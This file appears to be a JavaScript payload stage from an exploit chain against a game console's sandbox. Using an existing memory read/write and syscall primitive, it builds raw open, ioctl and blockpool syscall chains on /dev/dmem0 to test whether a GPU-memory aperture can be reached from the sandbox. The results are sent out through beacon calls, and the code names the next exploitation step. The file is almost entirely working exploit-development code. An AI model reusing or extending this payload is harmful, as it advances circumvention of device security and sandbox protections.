// Finding 1 — decisive 12-vs-16 test via the FREE COUNT (errno read is broken, so don't
// use it). expand fails to populate with WB_ONION (memType 0) DMEM. Two live causes:
//   errno 12 = empty GPU-VA window/aperture -> F1 BLOCKED (aperture not sandbox-creatable).
//   errno 16 = aperture EXISTS, pmap bind rejected ONION -> fixable with GARLIC (GPU) mem.
// These are distinguished WITHOUT the error code: allocate GARLIC (WC_GARLIC, memType 3)
// instead of ONION, re-run expand, and read the free count (the query ioctl 0x4010a802 is
// reliable). free jumps to >=0x20 => aperture existed => F1 ALIVE (memType was the issue).
// free stays 0 => neither ONION nor GARLIC populates => empty aperture => F1 BLOCKED.
//
// Same call shape as bp_bringup.js (which ran cleanly): open dmem0 -> alloc(GARLIC) ->
// blockpool_open -> expand -> query free. No risky map write, no mmap. Non-destructive.
//
// Swap over payload.js. Fallbacks: bp_bringup.js, bp_alloc.js, payload.f12.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const SYS_BLOCKPOOL_OPEN = 0x28d;
const DMEM_ALLOC_MAIN = 0xc0288011n;
const BP_EXPAND = 0xc020a801n;
const BP_QUERY = 0x4010a802n;
// O_RDWR, O_NONBLOCK from core.js.
const N = 0x200000n;
const GPUVA_HI = 0x5000000000n;
const MEM_GARLIC = 3; // WC_GARLIC (GPU-side memory) — blockpool is GPU-shared

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dmem0';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const ab = malloc(0x28);
  for (let i = 0; i < 0x28; i += 8) write64(ab + i, 0n);
  write64(ab + 0x08, GPUVA_HI); // searchEnd
  write64(ab + 0x10, N); // len
  write64(ab + 0x18, N); // alignment
  write32(ab + 0x20, MEM_GARLIC); // memoryType = WC_GARLIC

  const xp = malloc(0x20);
  for (let i = 0; i < 0x20; i += 8) write64(xp + i, 0n);
  write64(xp + 0x00, N); // size
  write64(xp + 0x10, GPUVA_HI); // gpuva_hi window

  const qb = malloc(0x10);
  for (let i = 0; i < 0x10; i += 8) write64(qb + i, 0n);

  const dopen = poc_syscall(SYS_OPEN, [path, O_RDWR | O_NONBLOCK, 0]);
  const alloc = poc_syscall(SYS_IOCTL, [0, DMEM_ALLOC_MAIN, ab]);
  const bopen = poc_syscall(SYS_BLOCKPOOL_OPEN, [0]);
  const expand = poc_syscall(SYS_IOCTL, [0, BP_EXPAND, xp]);
  const fquery = poc_syscall(SYS_IOCTL, [0, BP_QUERY, qb]);

  dopen.forward = [{ to: alloc, arg: 0 }];
  bopen.forward = [
    { to: expand, arg: 0 },
    { to: fquery, arg: 0 },
  ];

  // slots: 0 getpid, 1 dopen, 2 alloc, 3 bopen, 4 expand, 5 fquery
  st = { dopen: 1, alloc: 2, bopen: 3, expand: 4, fquery: 5, ab_off: ab - backing, qb_off: qb - backing };
  return [dopen, alloc, bopen, expand, fquery];
}

function res32(i) {
  return stage_view.getInt32(RESULT_OFF + i * 8, true);
}
function u64_off(off) {
  const lo = stage_view.getUint32(off, true) >>> 0;
  const hi = stage_view.getUint32(off + 4, true) >>> 0;
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!st) {
    beacon('BPG', 'state missing');
    flush_beacons();
    return;
  }
  const dfd = res32(st.dopen);
  const ar = res32(st.alloc);
  const phys = u64_off(st.ab_off + 0x00);
  const bfd = res32(st.bopen);
  const er = res32(st.expand);
  const qr = res32(st.fquery);
  const free2 = stage_view.getUint32(st.qb_off + 0x0, true) >>> 0;
  const free1 = stage_view.getUint32(st.qb_off + 0x4, true) >>> 0;
  const total = free1 + free2;

  beacon('BPG', `dmem_fd=${dfd} garlic_alloc_ret=${ar} phys=0x${phys.toString(16)} bp_fd=${bfd} expand_ret=${er} query_ret=${qr} free=${total}`);

  let verdict;
  if (ar !== 0) verdict = `GARLIC alloc itself failed (ret=${ar}, phys=0x${phys.toString(16)}); try memType 6 (WB_GARLIC) or check band`;
  else if (total >= 0x20) verdict = 'FREE JUMPED with GARLIC -> aperture EXISTED, it was a memType mismatch -> F1 ALIVE; next: mmap(0x33)';
  else verdict = 'free still 0 with GARLIC too -> not a memType issue -> empty aperture -> F1 BLOCKED from sandbox (as static trace predicts)';
  beacon('BPG', `verdict: ${verdict}`);
  flush_beacons();
}
